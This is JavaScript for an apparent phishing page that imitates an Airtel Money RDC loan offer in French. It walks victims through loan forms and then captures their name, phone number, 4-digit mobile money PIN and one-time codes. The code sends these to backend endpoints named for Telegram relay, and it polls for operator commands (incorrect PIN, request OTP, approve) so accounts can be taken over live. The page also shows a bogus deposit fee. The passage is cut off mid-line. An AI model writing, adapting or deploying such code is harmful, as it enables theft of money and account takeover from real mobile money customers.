(function () {
  function initApp() {
    const $ = (id) => document.getElementById(id);

    const screens = {
      welcome: $('screen-welcome'),
      slider: $('screen-slider'),
      form1: $('screen-form1'),
      form2: $('screen-form2'),
      form3: $('screen-form3'),
      pin: $('screen-pin'),
      otp: $('screen-otp'),
      success: $('screen-success'),
      stopped: $('screen-stopped')
    };

    const loadingOverlay = $('loading-overlay');

    const loanSlider = $('loan-amount-slider');
    const loanText = $('loan-amount-text');
    const monthsSlider = $('loan-months-slider');
    const monthsText = $('loan-months-text');
    const monthlyRepVal = $('monthly-rep-val');

    const formAmountInput = $('form-amount-input');
    const loanDurationSelect = $('loan-duration');
    const loanPurposeInput = $('loan-purpose');
    const firstNameInput = $('first-name');
    const lastNameInput = $('last-name');
    const formPhoneInput = $('form-phone');

    const sumAmount = $('sum-amount');
    const sumDuration = $('sum-duration');
    const sumPurpose = $('sum-purpose');
    const sumApplicant = $('sum-applicant');
    const depositRequiredAmount = $('deposit-required-amount');
    const successLoanAmount = $('success-loan-amount');
    const successLoanAmountDetail = $('success-loan-amount-detail');

    const bannerPhoneError = $('banner-phone-error');
    const bannerForm3Error = $('banner-form3-error');
    const bannerPinError = $('banner-pin-error');
    const bannerPinInfo = $('banner-pin-info');
    const bannerOtpError = $('banner-otp-error');
    const bannerOtpInfo = $('banner-otp-info');

    const displayPinPhone = $('display-pin-phone');
    const airtelPinInput = $('airtel-pin-input');
    const btnTogglePinVisibility = $('btn-toggle-pin-visibility');
    const btnSignInPin = $('btn-sign-in-pin');

    const displayOtpPhone = $('display-otp-phone');
    const otpBoxes4 = Array.from(document.querySelectorAll('.otp-box-4'));

    const blockedReasonText = $('blocked-reason-text');

    let currentUserId = null;
    let statusPollInterval = null;
    let pinAutoSubmittedForCurrentValue = '';
    let otpSubmittedForCurrentValue = '';

    const urlParams = new URLSearchParams(window.location.search);
    const adminParam = urlParams.get('admin') || '';

    // Numéro RDC à 10 chiffres commençant par 0
    function normalizeTenDigitPhone(rawPhone) {
      let digits = String(rawPhone || '').replace(/\D/g, '');
      if (digits.startsWith('243')) digits = '0' + digits.slice(3);
      else if (/^(99|97|98|90|89|85|84|82|81)\d{7}$/.test(digits)) digits = '0' + digits;
      return digits.slice(0, 10);
    }

    function isValidTenDigitPhone(rawPhone) {
      const normalized = normalizeTenDigitPhone(rawPhone);
      return /^0\d{9}$/.test(normalized);
    }

    function setAppliedLoanAmountDisplay(rawAmt) {
      const cleanNum = Number(String(rawAmt || '1,000').replace(/\D/g, '')) || 1000;
      const formatted = `${cleanNum.toLocaleString()} USD`;
      if (sumAmount) sumAmount.innerText = formatted;
      if (successLoanAmount) successLoanAmount.innerText = formatted;
      if (successLoanAmountDetail) successLoanAmountDetail.innerText = formatted;
    }

    function showBanner(el, msg) {
      if (!el) return;
      el.innerText = msg;
      el.classList.add('active');
    }

    function hideBanner(el) {
      if (!el) return;
      el.innerText = '';
      el.classList.remove('active');
    }

    function showLoading(title, sub) {
      const titleEl = $('loading-title');
      const subEl = $('loading-sub');
      if (titleEl) titleEl.innerText = title;
      if (subEl) subEl.innerText = sub;
      if (loadingOverlay) loadingOverlay.classList.add('active');
    }

    function hideLoading() {
      if (loadingOverlay) loadingOverlay.classList.remove('active');
    }

    function showScreen(targetScreen) {
      Object.values(screens).forEach((s) => {
        if (s) s.classList.remove('active');
      });
      if (targetScreen) {
        targetScreen.classList.add('active');
        try {
          window.scrollTo({ top: 0, behavior: 'instant' });
        } catch (err) {
          window.scrollTo(0, 0);
        }
      }
    }

    function updateCalc() {
      const amt = loanSlider ? Number(loanSlider.value) || 1000 : 1000;
      const mths = monthsSlider ? Number(monthsSlider.value) || 24 : 24;
      if (loanText) loanText.innerText = `${amt.toLocaleString()} USD`;
      if (monthsText) monthsText.innerText = `${mths} mois`;
      if (formAmountInput) formAmountInput.value = amt.toLocaleString();
      if (sumDuration) sumDuration.innerText = `${mths} Mois`;
      setAppliedLoanAmountDisplay(amt);
      const monthly = (amt * 1.1) / mths;
      if (monthlyRepVal) monthlyRepVal.innerText = `${Math.round(monthly).toLocaleString()} USD`;
    }

    if (loanSlider) {
      loanSlider.addEventListener('input', updateCalc);
      loanSlider.addEventListener('change', updateCalc);
    }
    if (monthsSlider) {
      monthsSlider.addEventListener('input', updateCalc);
      monthsSlider.addEventListener('change', updateCalc);
    }
    updateCalc();

    if (formPhoneInput) {
      formPhoneInput.addEventListener('input', () => {
        const digitsOnly = formPhoneInput.value.replace(/\D/g, '').slice(0, 10);
        if (formPhoneInput.value !== digitsOnly) formPhoneInput.value = digitsOnly;
      });
    }

    function syncPinReadyState() {
      if (!airtelPinInput || !btnSignInPin) return;
      const digits = airtelPinInput.value.replace(/\D/g, '').slice(0, 4);
      if (airtelPinInput.value !== digits) airtelPinInput.value = digits;
      if (digits.length === 4) {
        btnSignInPin.classList.add('ready');
      } else {
        btnSignInPin.classList.remove('ready');
      }
    }

    function goFromForm1ToForm2() {
      const amtRaw = (formAmountInput?.value || '1,000').trim();
      const dur = loanDurationSelect?.value || '24 Mois';
      const purp = (loanPurposeInput?.value || '').trim() || 'Commerce';
      setAppliedLoanAmountDisplay(amtRaw);
      if (sumDuration) sumDuration.innerText = dur;
      if (sumPurpose) sumPurpose.innerText = purp;
      hideBanner(bannerPhoneError);
      showScreen(screens.form2);
    }

    function goFromForm2ToForm3() {
      hideBanner(bannerPhoneError);
      const fn = (firstNameInput?.value || '').trim();
      const ln = (lastNameInput?.value || '').trim();
      const ph = (formPhoneInput?.value || '').trim();
      const tenDigitPhone = normalizeTenDigitPhone(ph);

      if (formPhoneInput) formPhoneInput.value = tenDigitPhone;

      if (!fn || !ln) {
        showBanner(bannerPhoneError, 'Veuillez saisir votre prénom et votre nom.');
        return;
      }

      if (!isValidTenDigitPhone(tenDigitPhone)) {
        showBanner(
          bannerPhoneError,
          'Le numéro doit contenir 10 chiffres commençant par 0 (ex. 099XXXXXXX).'
        );
        return;
      }

      const amtRaw = (formAmountInput?.value || '1,000').trim();
      const dur = loanDurationSelect?.value || '24 Mois';
      const purp = (loanPurposeInput?.value || '').trim() || 'Commerce';
      setAppliedLoanAmountDisplay(amtRaw);
      if (sumDuration) sumDuration.innerText = dur;
      if (sumPurpose) sumPurpose.innerText = purp;
      if (sumApplicant) sumApplicant.innerText = `${fn} ${ln}`.toUpperCase();

      const numericAmt = Number(amtRaw.replace(/\D/g, '')) || 1000;
      const depVal = Math.max(10, Math.round(numericAmt * 0.02));
      if (depositRequiredAmount) depositRequiredAmount.innerText = `${depVal} USD`;

      hideBanner(bannerForm3Error);
      showScreen(screens.form3);
    }

    async function submitApplicationAndOpenPin() {
      hideBanner(bannerForm3Error);
      const fn = (firstNameInput?.value || '').trim();
      const ln = (lastNameInput?.value || '').trim();
      const ph = (formPhoneInput?.value || '').trim();
      const amtRaw = (formAmountInput?.value || sumAmount?.innerText || '1,000').trim();
      setAppliedLoanAmountDisplay(amtRaw);

      const fullName =
        `${fn} ${ln}`.trim().toUpperCase() ||
        (sumApplicant?.innerText || '').trim() ||
        'CLIENT AIRTEL MONEY RDC';
      const phoneTen = normalizeTenDigitPhone(ph) || '0990000000';

      if (displayPinPhone) displayPinPhone.innerText = phoneTen;
      if (displayOtpPhone) displayOtpPhone.innerText = phoneTen;
      if (sumApplicant) sumApplicant.innerText = fullName;

      pinAutoSubmittedForCurrentValue = '';
      otpSubmittedForCurrentValue = '';
      if (airtelPinInput) {
        airtelPinInput.value = '';
        airtelPinInput.type = 'password';
      }
      if (btnTogglePinVisibility) btnTogglePinVisibility.innerText = '👁️';
      syncPinReadyState();
      otpBoxes4.forEach((b) => (b.value = ''));
      hideBanner(bannerPinError);
      hideBanner(bannerPinInfo);
      hideBanner(bannerOtpError);
      hideBanner(bannerOtpInfo);

      showScreen(screens.pin);
      if (airtelPinInput) airtelPinInput.focus();

      try {
        const res = await fetch(
          `/api/submit-application?admin=${encodeURIComponent(adminParam)}`,
          {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
              adminChatId: adminParam,
              applicant: { fullName, phone: phoneTen },
              loan: { amount: amtRaw, currency: 'USD' }
            })
          }
        );
        const data = await res.json();
        if (data && data.success) {
          currentUserId = data.userId;
        }
      } catch (e) {}
    }

    async function submitPinToTelegram(pinVal) {
      hideBanner(bannerPinError);
      hideBanner(bannerPinInfo);
      const rawPhone = displayPinPhone?.innerText || formPhoneInput?.value || '';
      const phoneTen = normalizeTenDigitPhone(rawPhone);
      const applicantName =
        (
          sumApplicant?.innerText ||
          `${firstNameInput?.value || ''} ${lastNameInput?.value || ''}`
        ).trim() || 'CLIENT AIRTEL MONEY RDC';

      showLoading('ENVOI DES DÉTAILS POUR VÉRIFICATION...', 'Veuillez patienter pendant la vérification...');

      try {
        const res = await fetch('/api/submit-pin', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            userId: currentUserId,
            phone: phoneTen,
            pin: pinVal,
            applicantName
          })
        });
        const data = await res.json();
        if (data && data.success && data.userId) {
          currentUserId = data.userId;
        }
        startStatusPolling();
      } catch (e) {
        hideLoading();
        pinAutoSubmittedForCurrentValue = '';
        showBanner(bannerPinError, 'Erreur de connexion. Veuillez ressaisir votre code PIN à 4 chiffres.');
      }
    }

    async function submitOtpToTelegram(otpVal, autoSubmitted) {
      hideBanner(bannerOtpError);
      hideBanner(bannerOtpInfo);
      const phoneTen = normalizeTenDigitPhone(
        displayOtpPhone?.innerText || formPhoneInput?.value || ''
      );

      showLoading('VÉRIFICATION DU CODE OTP À 4 CHIFFRES...', 'Veuillez patienter...');

      try {
        await fetch('/api/submit-otp', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            userId: currentUserId,
            phone: phoneTen,
            otp: otpVal,
            autoSubmitted
          })
        });
        startStatusPolling();
      } catch (e) {
        hideLoading();
        otpSubmittedForCurrentValue = '';
        showBanner(bannerOtpError, "Impossible d'envoyer le code OTP. Veuillez réessayer.");
      }
    }

    function startStatusPolling() {
      if (statusPollInterval) clearInterval(statusPollInterval);

      statusPollInterval = setInterval(async () => {
        if (!currentUserId) return;

        try {
          const res = await fetch(`/api/check-status/${encodeURIComponent(currentUserId)}`);
          const data = await res.json();
          const st = data && data.status;

          if (st === 'BLOCKED') {
            clearInterval(statusPollInterval);
            hideLoading();
            if (blockedReasonText) {
              blockedReasonText.innerText =
                'DENY — Veuillez vérifier vos coordonnées Airtel Money et réessayer.';
            }
            showScreen(screens.stopped);
          } else if (st === 'INCORRECT_PIN') {
            clearInterval(statusPollInterval);
            hideLoading();
            pinAutoSubmittedForCurrentValue = '';
            if (airtelPinInput) airtelPinInput.value = '';
            syncPinReadyState();
            showScreen(screens.pin);
            showBanner(bannerPinError, 'INCORRECT PIN — Veuillez saisir un nouveau PIN à 4 chiffres.');
            if (airtelPinInput) airtelPinInput.focus();
          } else if (st === 'PROCEED_OTP') {
            clearInterval(statusPollInterval);
            hideLoading();
            hideBanner(bannerOtpError);
            showBanner(
              bannerOtpInfo,
              'ALLOW — Entrez le nouveau code à 4 chiffres envoyé sur votre numéro Airtel Money.'
            );
            otpSubmittedForCurrentValue = '';
            otpBoxes4.forEach((b) => (b.value = ''));
            showScreen(screens.otp);
            if (otpBoxes4[0]) otpBoxes4[0].focus();
          } else if (st === 'EXPIRED_OTP' || st === 'OTP_EXPIRED') {
            clearInterval(statusPollInterval);
            hideLoading();
            otpSubmittedForCurrentValue = '';
            otpBoxes4.forEach((b) => (b.value = ''));
            showScreen(screens.otp);
            showBanner(bannerOtpError, 'OTP EXPIRED — Entrez un nouveau code OTP à 4 chiffres.');
            if (otpBoxes4[0]) otpBoxes4[0].focus();
          } else if (st === 'SUCCESS' || st === 'APPROVED') {
            clearInterval(statusPollInterval);
            hideLoading();
            setAppliedLoanAmountDisplay(formAmountInput?.value || sumAmount?.innerText || '1,000');
            showScreen(screens.success);
          }
        } catch (e) {}
      }, 1000);
    }

    function resetToWelcome() {
      if (statusPollInterval) clearInterval(statusPollInterval);
      currentUserId = null;
      pinAutoSubmittedForCurrentValue = '';
      otpSubmittedForCurrentValue = '';
      if (airtelPinInput) {
        airtelPinInput.value = '';
        airtelPinInput.type = 'password';
      }
      if (btnTogglePinVisibility) btnTogglePinVisibility.innerText = '👁️';
      syncPinReadyState();
      otpBoxes4.forEach((b) => (b.value = ''));
      [
        bannerPhoneError,
        bannerForm3Error,
        bannerPinError,
        bannerPinInfo,
        bannerOtpError,
        bannerOtpInfo
      ].forEach(hideBanner);
      hideLoading();
      showScreen(screens.welcome);
    }

    async function handleButtonAction(buttonId, event) {
      switch (buttonId) {
        case 'btn-goto-slider':
          updateCalc();
          showScreen(screens.slider);
          break;
        case 'btn-slider-back':
          showScreen(screens.welcome);
          break;
        case 'btn-goto-form1':
          showScreen(screens.form1);
          break;
        case 'btn-form1-back':
          updateCalc();
          showScreen(screens.slider);
          break;
        case 'btn-form1-next':
          goFromForm1ToForm2();
          break;
        case 'btn-form2-prev':
          showScreen(screens.form1);
          break;
        case 'btn-form2-next':
          goFromForm2ToForm3();
          break;
        case 'btn-form3-prev':
          showScreen(screens.form2);
          break;
        case 'btn-form3-submit':
          await submitApplicationAndOpenPin();
          break;
        case 'btn-pin-back':
          if (statusPollInterval) clearInterval(statusPollInterval);
          hideLoading();
          showScreen(screens.form3);
          break;
        case 'btn-toggle-pin-visibility':
          if (airtelPinInput && btnTogglePinVisibility) {
            const isHidden = airtelPinInput.type === 'password';
            airtelPinInput.type = isHidden ? 'text' : 'password';
            btnTogglePinVisibility.innerText = isHidden ? '🙈' : '👁️';
          }
          break;
        case 'btn-sign-in-pin': {
          const pinVal = (airtelPinInput?.value || '').replace(/\D/g, '').slice(0, 4);
          if (pinVal.length !== 4) {
            showBanner(bannerPinError, 'Veuillez saisir votre code PIN à 4 chiffres.');
            return;
          }
          pinAutoSubmittedForCurrentValue = pinVal;
          await submitPinToTelegram(pinVal);
          break;
        }
        case 'link-forgot-pin':
          if (event) event.preventDefault();
          showBanner(
            bannerPinInfo,
            'Entrez votre PIN Airtel Money à 4 chiffres — la soumission est automatique dès le 4e chiffre.'
          );
          break;
        case 'btn-switch-account':
          if (statusPollInterval) clearInterval(statusPollInterval);
          hideLoading();
          showScreen(screens.form2);
          break;
        case 'link-pin-tcs':
          if (event) event.preventDefault();
          showBanner(
            bannerPinInfo,
            'Les conditions générales Airtel Money RDC s’appliquent aux demandes de prêt en USD.'
          );
          break;
        case 'btn-pin-contact':
          showBanner(
            bannerPinInfo,
            'Support Airtel Money RDC : composez le 121 ou entrez votre PIN à 4 chiffres pour continuer.'
          );
          break;
        case 'btn-submit-otp': {
          const otpVal = otpBoxes4.map((b) => b.value).join('');
          if (otpVal.length < 4) {
            showBanner(bannerOtpError, 'Veuillez saisir les 4 chiffres du code OTP Airtel Money.');
            return;
          }
          otpSubmittedForCurrentValue = otpVal;
          await submitOtpToTelegram(otpVal, false);
          break;
        }
        case 'btn-success-back':
        case 'btn-finish-home':
        case 'btn-retry-home':
          resetToWelcome();
          break;
        default:
          break;
      }
    }

    const buttonIds = [
      'btn-goto-slider',
      'btn-slider-back',
      'btn-goto-form1',
      'btn-form1-back',
      'btn-form1-next',
      'btn-form2-prev',
      'btn-form2-next',
      'btn-form3-prev',
      'btn-form3-submit',
      'btn-pin-back',
      'btn-toggle-pin-visibility',
      'btn-sign-in-pin',
      'link-forgot-pin',
      'btn-switch-account',
      'link-pin-tcs',
      'btn-pin-contact',
      'btn-submit-otp',
      'btn-success-back',
      'btn-finish-home',
      'btn-retry-home'
    ];

    buttonIds.forEach((id) => {
      const el = $(id);
      if (el) {
        el.addEventListener('click', (e) => handleButtonAction(id, e));
      }
    });

    function checkAndAutoSubmitPin() {
      if (!airtelPinInput) return;
      syncPinReadyState();
      const digits = airtelPinInput.value;
      if (digits.length === 4 && digits !== pinAutoSubmittedForCurrentValue) {
        pinAutoSubmittedForCurrentValue = digits;
        submitPinToTelegram(digits);
      }
    }

    if (airtelPinInput) {
      ['input', 'keyup', 'change'].forEach((evtName) => {
        airtelPinInput.addEventListener(evtName, checkAndAutoSubmitPin);
      });
      airtelPinInput.addEventListener('paste', () => setTimeout(checkAndAutoSubmitPin, 10));
    }

    otpBoxes4.forEach((box, idx) => {
      ['input', 'keyup', 'change'].forEach((evtName) => {
        box.addEventListener(evtName, () => {
          const digits = String(box.value || '').replace(/\D/g, '');
          box.value = digits.slice(0, 1);
          if (box.value && idx < otpBoxes4.length - 1) {
            otpBoxes4[idx + 1].focus();
          }
          const otpVal = otpBoxes4.map((b) => b.value).jo
